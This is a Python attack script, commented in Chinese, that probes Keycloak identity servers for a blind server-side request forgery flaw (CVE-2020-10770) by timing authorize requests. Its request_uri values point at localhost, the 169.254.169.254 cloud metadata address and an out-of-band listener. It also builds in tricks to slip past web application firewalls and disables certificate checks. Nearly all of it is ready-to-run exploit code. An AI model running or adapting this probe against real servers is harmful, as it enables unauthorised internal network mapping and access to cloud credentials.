#!/usr/bin/env python3
# Keycloak OIDC authorize request_uri 盲 SSRF 计时探针
# CVE-2020-10770（Keycloak <12.0.2 / RH-SSO 7.3.x）
# 用法:
#   python3 keycloak_request_uri_ssrf.py <IDP_HOST> <REALM> <CLIENT_ID> [ALLOWED_REDIRECT_ORIGIN]
# 例:
#   python3 keycloak_request_uri_ssrf.py idp.example.com internet some-public-client https://www.example.com/
#
# 说明:
#   - 原生 socket+ssl 直连 443，不经 requests/环境代理（mitmproxy 会在握手期被边缘 WAF 阻断，耗时读数失真）
#   - 路径每段尾部追加 ;x=.css + Cookie: security=true（绕 Radware/Azion 一类按字面 URI 匹配的前置设备；不需要时无害）
#   - 每个样本跑 REPEAT 次，打印中位数与「相对基线」的差值，避免单次抖动误判
import sys, socket, ssl, time, statistics, urllib.parse

HOST = sys.argv[1]
REALM = sys.argv[2]
CLIENT_ID = sys.argv[3]
REDIRECT = sys.argv[4] if len(sys.argv) > 4 else 'https://%s/' % HOST
PORT = 443
REPEAT = 3
TIMEOUT = 75          # 目标侧挂起常达 60s+，要留够窗口才能看到"挂起"而不是"超时即失败"
MATRIX = ';x=.css'    # matrix 参数绕 WAF；目标无 WAF 时同样可用

PATH = ('/auth/realms/%s/protocol/openid-connect/auth%s'
        % (REALM, MATRIX))


def raw_get(path, timeout=TIMEOUT):
    """返回 (status_line, elapsed, body_snippet)；超时返回 ('TIMEOUT', elapsed, '')"""
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        ctx.set_ciphers('DEFAULT@SECLEVEL=1')
    except Exception:
        pass
    t0 = time.time()
    try:
        s = socket.create_connection((HOST, PORT), timeout=timeout)
        sock = ctx.wrap_socket(s, server_hostname=HOST)
    except Exception as e:
        return ('CONNECT_FAIL: %s' % e, time.time() - t0, '')
    try:
        req = ('GET %s HTTP/1.1\r\n'
               'Host: %s\r\n'
               'Cookie: security=true\r\n'
               'User-Agent: Mozilla/5.0\r\n'
               'Accept: text/html\r\n'
               'Connection: close\r\n\r\n') % (path, HOST)
        sock.sendall(req.encode())
        buf = b''
        while True:
            chunk = sock.recv(65535)
            if not chunk:
                break
            buf += chunk
        elapsed = time.time() - t0
        text = buf.decode('latin-1', 'replace')
        status = text.split('\r\n', 1)[0]
        body = text.partition('\r\n\r\n')[2][:200].replace('\r\n', ' ')
        return (status, elapsed, body)
    except socket.timeout:
        return ('TIMEOUT', time.time() - t0, '')
    except Exception as e:
        return ('IO_FAIL: %s' % e, time.time() - t0, '')
    finally:
        try:
            sock.close()
        except Exception:
            pass


def build(request_uri=None, redirect=None, extra=None):
    q = [
        ('client_id', CLIENT_ID),
        ('redirect_uri', redirect or REDIRECT),
        ('response_type', 'code'),
        ('scope', 'openid'),
        ('state', 'artex%d' % int(time.time() % 100000)),
    ]
    if request_uri:
        q.append(('request_uri', request_uri))
    if extra:
        q.extend(extra)
    return PATH + '?' + urllib.parse.urlencode(q)


def sample(label, request_uri=None, redirect=None):
    times, last = [], ''
    for i in range(REPEAT):
        st, el, body = raw_get(build(request_uri, redirect))
        times.append(el)
        last = st
        if st.startswith('TIMEOUT'):
            # 挂起本身就是结论，不必重复三次等 3 分钟
            break
        time.sleep(1)
    med = statistics.median(times)
    print('[%-38s] %-30s %6.2fs  (samples: %s)'
          % (label, last[:30], med, ', '.join('%.2f' % t for t in times)))
    return med


def main():
    print('[*] target=%s realm=%s client_id=%s' % (HOST, REALM, CLIENT_ID))
    base = sample('baseline (no request_uri)')
    t_refused = sample('probe 127.0.0.1:1 (refused)', 'http://127.0.0.1:1/x.jwt')
    t_meta = sample('probe 169.254.169.254 (link-local)', 'http://169.254.169.254/latest/meta-data/')
    t_closed = sample('probe 192.0.2.1:80 (blackhole/TEST-NET)', 'http://192.0.2.1:80/x.jwt')
    # 开放端口探测：把下面换成你在同一网段确认开着的 host:port
    # t_open = sample('probe <open host:port>', 'http://10.0.0.10:8080/x.jwt')
    t_oob = sample('probe <your-ip>:18099 (OOB)', 'http://198.51.100.7:18099/d.jwt')

    print('\n[*] deltas vs baseline:')
    for name, v in [('refused', t_refused), ('link-local', t_meta),
                    ('blackhole', t_closed), ('oob', t_oob)]:
        print('    %-12s %+6.2fs' % (name, v - base))

    print('''
[判读]
  baseline 应快速返回 200 Keycloak 登录页（页内含 kc-form / 登录表单）。
  refused / open 端口：耗时略高于或明显高于基线 —— 说明服务端发起了 TCP 连接。
  link-local / blackhole：耗时跳到秒~十数秒 —— connect 等到超时，SSRF 直接证据。
  OOB 目标：若你侧 listener 0 命中但客户端挂起数十秒 → 抓取已发起、目标出站被过滤（盲 SSRF）。
  若全部样本与基线无差异 → 版本已修复（>=12.0.2）、client_id 不存在，或请求被前置 WAF 挡住。
  务必补一组「非法 redirect_uri 单独」对照：应快速 400 invalid redirect_uri；
  「非法 redirect_uri + request_uri」若变成挂起，即证明抓取先于 redirect_uri 校验。
''')


if __name__ == '__main__':
    if len(sys.argv) < 4:
        print(__doc__ or 'usage: %s HOST REALM CLIENT_ID [REDIRECT_ORIGIN]' % sys.argv[0])
        sys.exit(1)
    main()